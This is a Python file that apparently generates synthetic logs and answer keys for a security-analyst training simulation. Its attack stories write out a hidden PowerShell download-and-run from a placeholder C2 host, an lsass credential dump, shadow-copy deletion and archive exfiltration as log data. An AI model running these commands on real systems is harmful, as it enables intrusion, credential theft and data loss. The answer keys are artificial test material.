            "FalsePositive": "The change really happened at night, so the rule worked. Legitimate activity that matches a rule is Benign Positive.",
        },
        "lead_reactions": [
            {"when": {"picked_any": CONTAINMENT},
             "text": "You've locked Owen out halfway through an approved change, and Ellie still can't open the night desk mailbox. Check the change calendar before you contain an admin."},
            {"when": {"picked": "escalate"},
             "text": "You paged me about Owen? That change is on the calendar: CHG-2207."},
            {"when": {"correct": False},
             "text": "Owen's change was planned and approved (CHG-2207). Admin work at odd hours is normal when it's on the change calendar."},
            {"when": {}, "text": "Owen's late-night change, checked against the calendar. That's the habit."},
        ],
        "carry": [],
    }


def incident_nadia(ids):
    nadia = upn("nadia.ferreira")
    return {
        "id": "ALR-10474",
        "unless": "geo_rule_tuned",
        "arrives_at": "2026-12-11T04:31:20Z",
        "title": "Early sign-in from Iceland",
        "alert": {
            "id": "ALR-10474", "rule": "Sign-in from a country not seen for this user in 30 days",
            "severity": "Medium", "time": "2026-12-11T04:31:20Z", "user": nadia, "host": "LAPTOP-NF10",
            "summary": "Successful sign-in to Outlook from Reykjavik, Iceland (IS). This user's sign-ins in the last "
                       "30 days were all from Great Britain (GB).",
            "entities": [
                {"type": "Account", "value": nadia, "query": f'SigninLogs | where UserPrincipalName == "{nadia}" | order by TimeGenerated desc'},
                {"type": "IP", "value": NEW_OFFICE_IP, "query": f'SigninLogs | where IPAddress == "{NEW_OFFICE_IP}"'},
            ],
        },
        "comments": [],
        "sla": MEDIUM_SLA,
        "playbook": SUSPICIOUS_SIGNIN_PLAYBOOK,
        "truth": {
            "classification": "FalsePositive",
            "summary": f"Nadia Ferreira came in early to plan Friday's routes. Her first sign-in at the office since the "
                       f"office moved to its new internet line comes from {NEW_OFFICE_IP}, which the location database "
                       f"still places in Iceland. Nobody asked for the rule to be tuned after Thursday night, so it fires "
                       f"for every user on the new line. Correct outcome: False Positive, and ask for the rule to be tuned.",
            "timeline": [
                {"time": "2026-12-10T03:00:00Z", "text": "The office moves to its new internet line (CHG-2196)."},
                {"time": "2026-12-10 (daytime)", "text": "Nadia is off work."},
                {"time": "2026-12-11T04:30:55Z", "text": "Nadia signs in at the office from the new line. Alert fires."}],
            "techniques": [],
        },
        "checkpoints": [
            {"id": "cp_alert", "task": "Find the sign-in that triggered the alert",
             "finding": f"Nadia's sign-in from {NEW_OFFICE_IP} at 04:30, on her own laptop, placed in Reykjavik",
             "row_ids": ids["nadia_alert"], "why": "Start from the raw event behind the alert.",
             "how": f'SigninLogs | where UserPrincipalName == "{nadia}" and Country == "IS"'},
            {"id": "cp_scope", "task": "Check who else is using that address",
             "finding": "Dev and Ellie are on the same address tonight, from the office",
             "row_ids": ids["newip_n2"] + ids["newip_night"],
             "why": "Several people 'in Iceland' at once, all on office devices: it's the office's address.",
             "how": f'SigninLogs | where IPAddress == "{NEW_OFFICE_IP}" | order by TimeGenerated desc'},
            {"id": "cp_change", "task": "Find out why the office's address shows up abroad",
             "finding": f"The office's new internet line (CHG-2196), address {NEW_OFFICE_IP}",
             "row_ids": ids["chg_2196"] + ["m-08", "m-11"],
             "why": "The same location error as Thursday night: the rule still trusts the wrong location.",
             "how": 'ChangeRequests | where Title contains "internet"',
             "how_alt": "Or: IT's network change notice, or Priya's handover, in Mail."},
        ],
        "decoys": [
            {"label": "Tom Bryce's failed sign-ins from Amsterdam", "row_ids": ids["tom_noise"],
             "why": "Known noise (INC-5521), unrelated to Nadia."},
        ],
        "responses": {
            "required": [],
            "recommended": ["tune_rule"],
            "none_needed": True,
            "harmful": {
                "reset_password": "Nadia did nothing wrong; she's at her desk downstairs.",
                "revoke_sessions": "Signs Nadia out for a location glitch.",
                "disable_account": "Locks the planner out the morning of the Friday routes.",
                "isolate_host": "Cuts Nadia's laptop off for a location glitch.",
                "escalate": "Pages the shift lead for a known location database problem.",
            },
            "why": {
                "tune_rule": "It has fired for every user on the new office line since Thursday. Ask for it to be tuned.",
            },
        },
        "feedback": {
            "TruePositive": "Not an attack: it's the office's new internet line, the same location error as Thursday night.",
            "BenignPositive": "Nadia never signed in from Iceland: the location data is wrong, so it's a False Positive.",
            "FalsePositive": "The same broken location as Thursday night.",
        },
        "lead_reactions": [
            {"when": {"picked_any": CONTAINMENT},
             "text": "Nadia's locked out at her desk downstairs? It's the Iceland rule again. Undoing it."},
            {"when": {"correct": False},
             "text": "That's the same broken location as last night: the office line shows up as Iceland. False Positive."},
            {"when": {"picked": "tune_rule"}, "text": "The Iceland rule again, and this time it's getting tuned. Good."},
            {"when": {}, "text": "The Iceland rule fired again. It'll keep doing that until someone asks for it to be tuned."},
        ],
        "carry": [
            {"when": {"picked": "tune_rule"}, "set": "geo_rule_tuned", "clear": ["geo_rule_untuned"],
             "note": "You asked detection engineering to tune the 'new country' rule for the office's new address."},
        ],
    }


# --- Night 3 stories -----------------------------------------------------------------------

def story_endpoints(w):
    """Routine endpoint events from Friday lunchtime, when they start reaching the SIEM. Uses
    its own random stream so the rest of the world doesn't shift."""
    rng = random.Random(SEED + 3)
    apps = [("OUTLOOK.EXE", OFFICE_DIR), ("EXCEL.EXE", OFFICE_DIR), ("WINWORD.EXE", OFFICE_DIR),
            ("msedge.exe", "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\"),
            ("Teams.exe", "C:\\Users\\{u}\\AppData\\Local\\Microsoft\\Teams\\")]
    for short in DAY_STAFF:
        laptop = w.device_of[short][0]
        for _ in range(rng.randint(3, 5)):
            t = EDR_START + timedelta(hours=rng.uniform(0.1, 6.0))
            exe, folder = rng.choice(apps)
            w.device(t, laptop, "ProcessCreated", short, exe, folder.format(u=short), cmd=f'"{exe}"', parent="explorer.exe")
    w.device(D11 + timedelta(hours=12, minutes=31, seconds=4), "LAPTOP-JH09", "ProcessCreated", "jon.hale", "Update.exe",
             "C:\\Users\\jon.hale\\AppData\\Local\\Microsoft\\Teams\\", cmd='Update.exe --processStart "Teams.exe"',
             parent="Teams.exe", details="Teams updating itself", tag="jon_teams_update")
    for h, m in [(21, 5), (23, 40), (25, 12), (28, 20)]:
        w.device(D11 + timedelta(hours=h, minutes=m, seconds=rng.randint(0, 59)), "KIOSK-WH01", "ProcessCreated",
                 "dev.chauhan", "wpclient.exe", "C:\\Program Files\\Warehouse Portal\\", cmd='"wpclient.exe" --kiosk',
                 parent="explorer.exe")
    # FS-01's nightly backup, which finishes long before the archive job.
    w.device(D12 + timedelta(hours=1, seconds=4), "FS-01", "ProcessCreated", "svc-backup", "BackupAgent.exe",
             "C:\\Program Files\\Halden Backup\\", cmd='"BackupAgent.exe" --nightly --target \\\\BK-01\\fs01',
             parent="svchost.exe", details="Started by the Task Scheduler (task 'Nightly backup')", tag="backup_job")
    w.device(D12 + timedelta(hours=1, seconds=9), "FS-01", "NetworkConnection", "svc-backup", "BackupAgent.exe",
             remote="10.20.0.15", parent="svchost.exe", details="Outbound, port 445, to the backup appliance BK-01",
             tag="backup_job")
    w.device(D12 + timedelta(hours=4, seconds=31), "FS-01", "ProcessCreated", "SYSTEM", "MpCmdRun.exe",
             "C:\\Program Files\\Windows Defender\\", cmd='"MpCmdRun.exe" -SignatureUpdate', parent="svchost.exe")


def story_archive(w):
    """Owen schedules the approved archive job (CHG-2212) on Friday and tries it out; at 02:15
    on Saturday it renames last year's dispatch files on FS-01, one by one."""
    w.device(D11 + timedelta(hours=13, minutes=50, seconds=12), "FS-01", "ScheduledTaskCreated", "owen.pryce", "mmc.exe",
             SYS32, parent="explorer.exe",
             details="Task 'Halden Archive 2024' created: once, Sat 12 Dec 02:15, runs ArchiveAgent.exe --job archive-2024 "
                     "as svc-archive", tag="archive_task")
    w.device(D11 + timedelta(hours=14, seconds=6), "FS-01", "ProcessCreated", "owen.pryce", ARCHIVE_EXE, ARCHIVE_DIR,
             cmd=f'"{ARCHIVE_EXE}" --job archive-2024 --source D:\\Dispatch\\2024 --dry-run', parent="powershell.exe",
             details="Dry run: lists the files it would archive, changes nothing", tag="archive_dryrun")
    run = D12 + timedelta(hours=2, minutes=15)
    w.device(run, "FS-01", "ProcessCreated", "svc-archive", ARCHIVE_EXE, ARCHIVE_DIR,
             cmd=f'"{ARCHIVE_EXE}" --job archive-2024 --source D:\\Dispatch\\2024 --compress --suffix .arc',
             parent="svchost.exe", details="Started by the Task Scheduler (task 'Halden Archive 2024')", tag="archive_run")
    names = []
    for month in range(1, 13):
        for stem, ext in [("loading_list", "xlsx"), ("delivery_notes", "pdf"), ("route_sheets", "xlsx"),
                          ("fuel_log", "csv"), ("pallet_count", "xlsx")]:
            names.append(f"{stem}_2024-{month:02d}.{ext}")
    names += [f"dispatch_summary_2024_Q{q}.docx" for q in range(1, 5)]
    for i, name in enumerate(names):
        w.device(run + timedelta(seconds=20 + int(i * 10.5)), "FS-01", "FileRenamed", "svc-archive", name + ".arc",
                 "D:\\Dispatch\\2024\\", parent=ARCHIVE_EXE, details=f"Previous name: {name}; compressed",
                 tag="archive_renames")


def story_jon(w):
    """A macro-enabled 'speaker agenda' for the Dublin trip Jon is planning. He opens it on
    Friday evening; it plants a scheduled task that runs every night at 03:00."""
    jon, laptop = "jon.hale", "LAPTOP-JH09"
    w.signin(D11 + timedelta(hours=18, minutes=35, seconds=10), jon, "Outlook", w.home_ip[jon], "Manchester", "GB",
             tag="jon_evening")
    w.email(D11 + timedelta(hours=18, minutes=40, seconds=12), LURE_SENDER, upn(jon),
            "Dublin Logistics Summit: updated speaker agenda", attachment=LURE_FILE, tag="jon_lure")
    w.device(D11 + timedelta(hours=19, minutes=1, seconds=55), laptop, "FileCreated", jon, LURE_FILE,
             "C:\\Users\\jon.hale\\Downloads\\", parent="OUTLOOK.EXE", details="Saved from an email attachment",
             tag="jon_file")
    w.device(D11 + timedelta(hours=19, minutes=2, seconds=41), laptop, "ProcessCreated", jon, "WINWORD.EXE", OFFICE_DIR,
             cmd=f'"WINWORD.EXE" /n "C:\\Users\\jon.hale\\Downloads\\{LURE_FILE}"', parent="OUTLOOK.EXE", tag="jon_word")
    stage = f"IEX (New-Object Net.WebClient).DownloadString('http://{C2_IP}/stage1.ps1')"
    encoded = base64.b64encode(stage.encode("utf-16-le")).decode()
    w.device(D11 + timedelta(hours=19, minutes=3, seconds=5), laptop, "ProcessCreated", jon, "powershell.exe", PS_DIR,
             cmd=f"powershell.exe -nop -w hidden -enc {encoded}", parent="WINWORD.EXE",
             details=f"Decoded command: {stage}", tag="jon_macro_ps")
    w.device(D11 + timedelta(hours=19, minutes=3, seconds=7), laptop, "NetworkConnection", jon, "powershell.exe",
             remote=C2_IP, parent="WINWORD.EXE", details="Outbound, port 80", tag="jon_c2")
    task_cmd = f"powershell.exe -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://{C2_IP}/a.ps1')\""
    w.device(D11 + timedelta(hours=19, minutes=3, seconds=22), laptop, "ScheduledTaskCreated", jon, "schtasks.exe", SYS32,
             parent="powershell.exe", details=f"Task 'OneDrive Sync Helper' created: daily at 03:00, runs {task_cmd}",
             tag="jon_task")
    w.device(D12 + timedelta(hours=3, seconds=12), laptop, "ProcessCreated", jon, "powershell.exe", PS_DIR, cmd=task_cmd,
             parent="svchost.exe", details="Started by the Task Scheduler (task 'OneDrive Sync Helper')", tag="jon_task_run")
    w.device(D12 + timedelta(hours=3, seconds=14), laptop, "NetworkConnection", jon, "powershell.exe", remote=C2_IP,
             parent="svchost.exe", details="Outbound, port 80", tag="jon_c2")
    w.device(D12 + timedelta(hours=3, seconds=31), laptop, "ProcessCreated", jon, "whoami.exe", SYS32, cmd="whoami.exe /all",
             parent="powershell.exe", tag="jon_recon")
    w.device(D12 + timedelta(hours=3, seconds=36), laptop, "ProcessCreated", jon, "net.exe", SYS32,
             cmd='net.exe group "Domain Admins" /domain', parent="powershell.exe", tag="jon_recon")


def build_monday(w):
    """Sunday 13 December after night 4, the night into Monday, and the door system's history
    (connected to the SIEM on Sunday, so it only shows from night 5). Own random stream."""
    rng = random.Random(SEED + 5)
    for day in range(6):
        base = D8 + timedelta(days=day)
        if day < 4:
            for short in DAY_STAFF:
                if rng.random() < 0.85:
                    w.door(base + timedelta(hours=rng.uniform(7.4, 9.3)), "MAIN ENTRANCE", "Badge", short, "Granted")
        for short in ["dev.chauhan", "ellie.ward"]:
            w.door(base + timedelta(hours=rng.uniform(20.7, 21.2)), "MAIN ENTRANCE", "Badge", short, "Granted")
    for t in [D8 + timedelta(hours=10, minutes=22), D9 + timedelta(hours=14, minutes=7), D11 + timedelta(hours=11, minutes=40)]:
        w.door(t, "SERVER ROOM", "Badge", "owen.pryce", "Granted", tag="owen_server_badge")
    sun = D13
    for short in ["ravi.menon", "lena.marsh", "jon.hale", "mei.tanaka"]:
        w.signin(sun + timedelta(hours=rng.uniform(10.0, 20.0)), short, rng.choice(["Outlook", "Teams"]), w.home_ip[short],
                 "Manchester", "GB")
    for short in ["dev.chauhan", "ellie.ward"]:
        for _ in range(rng.randint(4, 6)):
            t = sun + timedelta(hours=21 + rng.uniform(0, 7.5))
            device = w.kiosk if (short == "dev.chauhan" and rng.random() < 0.5) else None
            w.office_signin(t, short, rng.choice(["Teams", "Outlook", "Warehouse Portal"]), device=device)
    for h in [21.4, 23.1, 24.6]:
        w.device(sun + timedelta(hours=h, seconds=rng.randint(0, 59)), "KIOSK-WH01", "ProcessCreated", "dev.chauhan",
                 "wpclient.exe", "C:\\Program Files\\Warehouse Portal\\", cmd='"wpclient.exe" --kiosk', parent="explorer.exe",
                 tag="kiosk_normal")
    w.device(D14 + timedelta(hours=1, seconds=2), "FS-01", "ProcessCreated", "svc-backup", "BackupAgent.exe",
             "C:\\Program Files\\Halden Backup\\", cmd='"BackupAgent.exe" --nightly --target \\\\BK-01\\fs01',
             parent="svchost.exe", details="Started by the Task Scheduler (task 'Nightly backup')", tag="backup_mon")
    w.signin(sun + timedelta(hours=15, minutes=10, seconds=22), "v-kestrel", "Vendor Remote Access", KESTREL_IP, "Leeds", "GB",
             device=("KESTREL-ENG07", ""), tag="kestrel_check")
    for _ in range(5):
        w.email(sun + timedelta(hours=rng.uniform(9.0, 20.0)), rng.choice(["news@logistics-weekly.example",
                "noreply@payroll-portal.example", upn(rng.choice(DAY_STAFF))]), upn(rng.choice(DAY_STAFF)),
                rng.choice(["Your weekly digest", "Monday rota", "Re: delivery slot change"]))


# --- Night 5 stories ---------------------------------------------------------------------

def story_door(w):
    """Someone in a hi-vis vest follows Dev in through the main entrance and tries the server
    room keypad with the code the fake Kestrel caller was after. If the code was changed on
    Sunday (door_code_reported), the door holds; if not, it opens, and a small device is
    plugged into the server network before they leave by the loading bay."""
    at = lambda h, m, s: D14 + timedelta(hours=h, minutes=m, seconds=s)
    w.door(at(1, 41, 5), "MAIN ENTRANCE", "Badge", "dev.chauhan", "Granted", tag="door_tailgate")
    for k, (m, s) in enumerate([(46, 12), (46, 31), (46, 58)]):
        w.door(at(1, m, s), "SERVER ROOM", "Keypad", "(code)", "Denied: wrong code", tag="door_attempts", when=DOOR_HELD)
    w.door(at(1, 47, 40), "LOADING BAY", "Push bar", "-", "Opened from inside", tag="door_exit", when=DOOR_HELD)
    w.door(at(1, 46, 12), "SERVER ROOM", "Keypad", "(code)", "Granted", tag="door_attempts", when=DOOR_OPEN)
    w.device(at(1, 55, 20), "FS-01", "NetworkConnection", "-", "", remote="10.20.0.199",
             details="Inbound from 10.20.0.199, port 445: a device nobody manages, on the server network",
             tag="rogue_device", when=DOOR_OPEN)
    w.door(at(1, 58, 40), "SERVER ROOM", "Push button", "-", "Opened from inside", tag="door_attempts", when=DOOR_OPEN)
    w.door(at(1, 59, 10), "LOADING BAY", "Push bar", "-", "Opened from inside", tag="door_exit", when=DOOR_OPEN)


def story_hotfix(w):
    """A look-alike Kestrel support domain emails Owen an 'urgent hotfix' after Sunday's
    upgrade. On call and half asleep, he runs it at 02:24. It's a remote access tool: it
    reads Windows' sign-in secrets, looks around, and then, on the attacker's clock, moves to
    FS-01, packs up the shares, sends them out, deletes the backups and starts encrypting.
    Each step after the alert only happens if the devices aren't isolated in time."""
    at = lambda h, m, s: D14 + timedelta(hours=h, minutes=m, seconds=s)
    owen = "owen.pryce"
    w.email(D13 + timedelta(hours=23, minutes=50, seconds=12), HOTFIX_SENDER, upn(owen),
            "Urgent: Warehouse Portal 7.4 hotfix (KB-7402) - apply before 03:00", urls=1, tag="hf_mail")
    w.click(at(2, 23, 40), owen, f"https://{HOTFIX_DOMAIN}/kb/7402", "ClickAllowed", tag="hf_click")
    w.device(at(2, 24, 5), OWEN_LAPTOP, "FileCreated", owen, HOTFIX_FILE, "C:\\Users\\owen.pryce\\Downloads\\",
             parent="msedge.exe", details=f"Downloaded from {HOTFIX_DOMAIN}", tag="hf_file")
    w.device(at(2, 24, 10), OWEN_LAPTOP, "ProcessCreated", owen, HOTFIX_FILE, "C:\\Users\\owen.pryce\\Downloads\\",
             cmd=f'"{HOTFIX_FILE}"', parent="explorer.exe",
             details="Not signed. Asked for administrator rights, and Owen said yes", tag="hf_run")
    w.device(at(2, 24, 13), OWEN_LAPTOP, "NetworkConnection", owen, HOTFIX_FILE, remote=C2_IP, parent="explorer.exe",
             details="Outbound, port 443", tag="hf_c2")
    w.device(at(2, 31, 40), OWEN_LAPTOP, "ProcessCreated", owen, "rundll32.exe", SYS32,
             cmd="rundll32.exe comsvcs.dll MiniDump (lsass.exe)", parent=HOTFIX_FILE,
             details="Read the memory of lsass.exe, where Windows keeps sign-in secrets", tag="hf_dump")
    w.device(at(2, 40, 12), OWEN_LAPTOP, "ProcessCreated", owen, "nltest.exe", SYS32, cmd="nltest /dclist:haldenrowe",
             parent=HOTFIX_FILE, tag="hf_recon")
    w.device(at(2, 40, 48), OWEN_LAPTOP, "ProcessCreated", owen, "net.exe", SYS32, cmd="net view \\\\FS-01",
             parent=HOTFIX_FILE, tag="hf_recon")
    # The attacker's clock: rows that only appear if each step goes ahead.
    st = lambda n: f"ALR-10531:{n}"
    w.device(at(3, 5, 10), "FS-01", "RemoteLogon", owen, "", details=f"From {OWEN_LAPTOP}, with Owen's admin account",
             stage=st("lateral"))
    w.device(at(3, 25, 30), "FS-01", "ProcessCreated", owen, "7z.exe", "C:\\ProgramData\\",
             cmd="7z.exe a -p C:\\ProgramData\\upd.7z D:\\Dispatch D:\\Finance", parent="cmd.exe", stage=st("staging"))
    w.device(at(3, 41, 2), "FS-01", "FileCreated", owen, "upd.7z", "C:\\ProgramData\\", parent="7z.exe",
             details="Encrypted archive, 3.8 GB", stage=st("staging"))
    w.device(at(3, 45, 15), "FS-01", "NetworkConnection", owen, "curl.exe", remote=EXFIL_IP, parent="cmd.exe",
             details=f"Upload to files.{DROP_DOMAIN}, 3.8 GB", stage=st("exfil"))
    w.device(at(4, 10, 5), "FS-01", "ProcessCreated", owen, "vssadmin.exe", SYS32, cmd="vssadmin delete shadows /all /quiet",
             parent="cmd.exe", details="Deleted the file server's shadow copies", stage=st("backups"))
    w.device(at(4, 10, 40), "FS-01", "ServiceStopped", owen, "BackupAgent.exe", "C:\\Program Files\\Halden Backup\\",
             details="Service 'Halden Backup' stopped", stage=st("backups"))
    for k, name in enumerate(["loading_list_2026-12.xlsx", "delivery_notes_2026-12.pdf", "route_sheets_2026-12.xlsx",
                              "invoices_2026-Q4.xlsx", "payroll_2026-12.csv"]):
        w.device(at(4, 25, 3 + k * 4), "FS-01", "FileRenamed", owen, name + ".lck", "D:\\Dispatch\\", parent="svchost.exe",
                 details=f"Previous name: {name}; encrypted", stage=st("encrypt"))
    w.device(at(4, 25, 30), "FS-01", "FileCreated", owen, "READ_ME_HALDEN.txt", "D:\\Dispatch\\", parent="svchost.exe",
             details="Ransom note", stage=st("encrypt"))


def story_kiosk(w):
    """Dev charges his phone on the warehouse kiosk: the port only charges (IT's policy)."""
    w.device(D14 + timedelta(hours=4, minutes=50, seconds=31), "KIOSK-WH01", "UsbDeviceConnected", "dev.chauhan", "",
             details="Apple iPhone. Charging only: data blocked by the kiosk USB policy", tag="usb")


# --- Night 4 stories ---------------------------------------------------------------------

def story_kestrel(w):
    """Kestrel Systems upgrades the Warehouse Portal remotely (CHG-2201, Sun 02:00-04:00). Their
    runbook creates a temporary local admin account on WP-DB01, and deletes it when done."""
    at = lambda h, m, s: D13 + timedelta(hours=h, minutes=m, seconds=s)
    gateway = "Remote Desktop from the vendor access gateway VG-01 (10.20.0.30)"
    w.signin(at(1, 58, 12), "v-kestrel", "Vendor Remote Access", KESTREL_IP, "Leeds", "GB",
             device=("KESTREL-ENG07", ""), tag="kestrel_signin")
    w.device(at(2, 1, 40), "WP-APP01", "RemoteLogon", "v-kestrel", "", details=gateway, tag="kestrel_logon")
    w.device(at(2, 2, 10), "WP-DB01", "RemoteLogon", "v-kestrel", "", details=gateway, tag="kestrel_logon")
    w.device(at(2, 3, 5), "WP-APP01", "ServiceStopped", "v-kestrel", "WarehousePortal.exe", "D:\\WarehousePortal\\",
             details="Service 'Warehouse Portal' stopped", tag="kestrel_stop")
    w.device(at(2, 6, 18), "WP-DB01", "UserAccountCreated", "v-kestrel", "net.exe", SYS32,
             cmd="net user kestrel_tmp /add", parent="cmd.exe", details="Local account 'kestrel_tmp' created", tag="kestrel_tmp")
    w.device(at(2, 6, 31), "WP-DB01", "UserAddedToGroup", "v-kestrel", "net.exe", SYS32,
             cmd="net localgroup Administrators kestrel_tmp /add", parent="cmd.exe",
             details="'kestrel_tmp' added to the local Administrators group", tag="kestrel_tmp")
    w.device(at(2, 9, 44), "WP-DB01", "ProcessCreated", "kestrel_tmp", "KestrelUpgrade.exe", "D:\\Kestrel\\Upgrade 7.4\\",
             cmd='"KestrelUpgrade.exe" --from 7.3.2 --to 7.4.0 --database WPDB', parent="explorer.exe",
             details="Signed by Kestrel Systems Ltd", tag="kestrel_upgrade")
    # Dev's kiosk can't reach the portal while it's down.
    w.device(at(2, 15, 22), "KIOSK-WH01", "ProcessCreated", "dev.chauhan", "wpclient.exe",
             "C:\\Program Files\\Warehouse Portal\\", cmd='"wpclient.exe" --kiosk', parent="explorer.exe",
             details="Could not connect to the Warehouse Portal server", tag="kiosk_retry")
    # After the alert: the upgrade finishes and the account goes, as the runbook says.
    w.device(at(3, 52, 40), "WP-DB01", "UserAccountDeleted", "v-kestrel", "net.exe", SYS32,
             cmd="net user kestrel_tmp /delete", parent="cmd.exe", details="Local account 'kestrel_tmp' deleted")
    w.device(at(3, 55, 3), "WP-APP01", "ServiceStarted", "v-kestrel", "WarehousePortal.exe", "D:\\WarehousePortal\\",
             details="Service 'Warehouse Portal' started (version 7.4.0)")


def story_spray(w):
    """A password spray from a hosting provider in Amsterdam: two passwords tried against ten
    accounts over IMAP, then a third round cut short when Clara Voss's account opens (old mail
    apps in Customer Service still sign in without MFA). Tom's failures look like his old
    phone (INC-5521), but that was fixed on Friday."""
    no_device = ("(unregistered)", "")
    attempt = 0
    for start, count, gap in [((2, 2, 0), 10, 96), ((2, 20, 0), 10, 96), ((2, 38, 0), 8, 24)]:
        t0 = D13 + timedelta(hours=start[0], minutes=start[1])
        for k, short in enumerate(SPRAY_TARGETS[:count]):
            t = t0 + timedelta(seconds=k * gap + (attempt * 7) % 11)
            ip = SPRAY_IPS[attempt % len(SPRAY_IPS)]
            attempt += 1
            if short == "clara.voss" and count == 8:
                w.signin(t + timedelta(seconds=4), short, "Exchange Online (IMAP4)", ip, "Amsterdam", "NL",
                         mfa="Not required (legacy authentication)", device=no_device, tag="spray_success")
                break
            w.signin(t, short, "Exchange Online (IMAP4)", ip, "Amsterdam", "NL", result=50126, device=no_device,
                     tag="spray_tom" if short == "tom.bryce" else "spray_attempts")
    ip = SPRAY_IPS[(attempt - 1) % len(SPRAY_IPS)]
    w.audit(D13 + timedelta(hours=2, minutes=44, seconds=50), "clara.voss", "New-InboxRule", ip,
            f"Name: 'Sync'; ForwardTo: cs.archive@{DROP_DOMAIN}; applies to all messages", tag="spray_rule")
    w.audit(D13 + timedelta(hours=2, minutes=46, seconds=12), "clara.voss", "MailItemsAccessed", ip,
            "IMAP4: 312 items synced from Inbox and Sent Items", tag="spray_access")
    w.email(D13 + timedelta(hours=2, minutes=49, seconds=30), upn("clara.voss"), f"cs.archive@{DROP_DOMAIN}",
            "FW: Customer complaint #4471 - Brightwater Foods", tag="spray_forward")


def story_jon_token(w):
    """Only in weeks where Jon's sessions were never revoked: the browser session his macro
    stole on Friday still works, and on Sunday night someone uses it to search his mail for
    prices and send them out."""
    t0 = D13 + timedelta(hours=3, minutes=36, seconds=10)
    w.signin(t0, "jon.hale", "Outlook", C2_IP, "Paris", "FR", mfa="MFA requirement satisfied by claim in the token",
             device=("(unregistered)", ""), tag="jon_token", when=JON_TOKEN)
    w.audit(t0 + timedelta(seconds=154), "jon.hale", "SearchQueryInitiated", C2_IP,
            "Search: 'pricing OR contract OR rates'", tag="jon_search", when=JON_TOKEN)
    w.audit(t0 + timedelta(seconds=190), "jon.hale", "MailItemsAccessed", C2_IP, "37 items opened in folder 'Customers'",
            tag="jon_search", when=JON_TOKEN)
    w.email(t0 + timedelta(seconds=235), upn("jon.hale"), f"j.hale.files@{DROP_DOMAIN}",
            "FW: 2027 pricing - Brightwater Foods", attachment="Pricing_2027_Brightwater.xlsx", tag="jon_exfil",
            when=JON_TOKEN)


def story_second_lure(w):
    """The fake summit domain tries again, this time on Lena, whom Jon covers for. Delivered
    if the domain was never blocked; blocked if it was."""
    t = D13 + timedelta(hours=3, minutes=20, seconds=44)
    subject = "Dublin Logistics Summit: speaker hotel and travel"
    w.email(t, LURE_SENDER, upn("lena.marsh"), subject, urls=1, attachment=LURE2_FILE, tag="lure2",
            when={"if": "summit_domain_open"})
    w.email(t, LURE_SENDER, upn("lena.marsh"), subject, action="Blocked", urls=1, attachment=LURE2_FILE,
            when={"unless": "summit_domain_open"})


def incident_archive(ids):
    return {
        "id": "ALR-10488",
        "arrives_at": "2026-12-12T02:27:31Z",
        "title": "Ransomware-like renames on the file server",
        "alert": {
            "id": "ALR-10488", "rule": "Possible ransomware: mass file renames with a new extension",
            "severity": "High", "time": "2026-12-12T02:27:31Z", "user": "svc-archive", "host": "FS-01",
            "summary": "64 files in D:\\Dispatch\\2024 on FS-01 were renamed with a new extension (.arc) by one process "
                       "within 12 minutes. Renaming many files with an unfamiliar extension is typical of ransomware "
                       "encrypting them.",
            "entities": [
                {"type": "Host", "value": "FS-01", "query": 'DeviceEvents | where DeviceName == "FS-01" | order by TimeGenerated desc'},
                {"type": "Account", "value": "svc-archive", "query": 'DeviceEvents | where AccountName == "svc-archive"'},
                {"type": "Process", "value": ARCHIVE_EXE, "query": f'DeviceEvents | where FileName == "{ARCHIVE_EXE}"'},
            ],
        },
        "comments": [{"author": "Priya Shah (evening shift)", "time": "2026-12-12T02:28:30Z",
                      "text": "Came in right before handover. I didn't touch it."}],
        "sla": HIGH_SLA,
        "playbook": {"name": "Ransomware triage", "steps": [
            {"id": "pb1", "text": "Find the process behind the file changes, and how it started."},
            {"id": "pb2", "text": "Look at what happened to the files: names, location, pace."},
            {"id": "pb3", "text": "Look for the usual signs: ransom notes, deleted backups or shadow copies, unknown tools."},
            {"id": "pb4", "text": "Check whether the activity was planned."},
            {"id": "pb5", "text": "Decide on containment. Isolating a server has a cost too."}]},
        "truth": {
            "classification": "BenignPositive",
            "summary": "On Friday afternoon Owen Pryce scheduled the approved change CHG-2212, a one-off job to archive last "
                       "year's dispatch files on FS-01, and tried it out with a dry run. At 02:15 the Task Scheduler "
                       "started ArchiveAgent.exe under the svc-archive service account; it compressed 64 files one by one "
                       "and gave each the archive extension .arc. To the detection rule, many renames with a new extension "
                       "look like ransomware encrypting files. But there was no ransom note, nothing touched the backups, "
                       "the tool is the archive vendor's agent in its own program folder, and it ran inside the change "
                       "window. Correct outcome: Benign Positive, no containment. Isolating FS-01 would have stopped "
                       "dispatch for the warehouse's night shift.",
            "timeline": [
                {"time": "2026-12-11T13:50:12Z", "text": "Owen creates the scheduled task 'Halden Archive 2024' on FS-01."},
                {"time": "2026-12-11T14:00:06Z", "text": "He dry-runs the archive agent: it lists files, changes nothing."},
                {"time": "2026-12-12T01:00:04Z", "text": "The nightly backup runs, as every night."},
                {"time": "2026-12-12T02:15:00Z", "text": "The scheduled task starts the archive agent as svc-archive."},
                {"time": "2026-12-12T02:15:20Z", "text": "64 files are compressed and renamed to .arc over 11 minutes."},
                {"time": "2026-12-12T02:27:31Z", "text": "Alert fires."}],
            "techniques": [],
        },
        "checkpoints": [
            {"id": "cp_process", "task": "Find the process behind the renames",
             "finding": "ArchiveAgent.exe, started by the Task Scheduler at 02:15 as svc-archive, with --job archive-2024 "
                        "--compress --suffix .arc",
             "row_ids": ids["archive_run"],
             "why": "The process tells you who did it and how. Here the command line itself says archive job, compress, "
                    "and the suffix that the alert complains about.",
             "how": 'DeviceEvents | where DeviceName == "FS-01" and ActionType == "ProcessCreated"'},
            {"id": "cp_files", "task": "Look at what happened to the files",
             "finding": "Last year's dispatch files, one folder, renamed one by one to .arc about ten seconds apart",
             "row_ids": ids["archive_renames"],
             "why": "Ransomware tends to tear through every folder it can reach as fast as it can and leave ransom notes. "
                    "This is one old folder, at a steady pace, with no notes.",
             "how": 'DeviceEvents | where DeviceName == "FS-01" and ActionType == "FileRenamed" | take 20'},
            {"id": "cp_task", "task": "Find out who set it up",
             "finding": "Owen created the scheduled task on Friday at 13:50 from his own session, and tried a dry run at 14:00",
             "row_ids": ids["archive_task"] + ids["archive_dryrun"],
             "why": "A named admin setting up the job in office hours, and testing it first, is planned work, not an intruder.",
             "how": 'DeviceEvents | where DeviceName == "FS-01" and AccountName == "owen.pryce"'},
            {"id": "cp_change", "task": "Check whether it was planned",
             "finding": "CHG-2212: an approved change to archive the 2024 dispatch records on FS-01, tonight from 02:00 to 05:00",
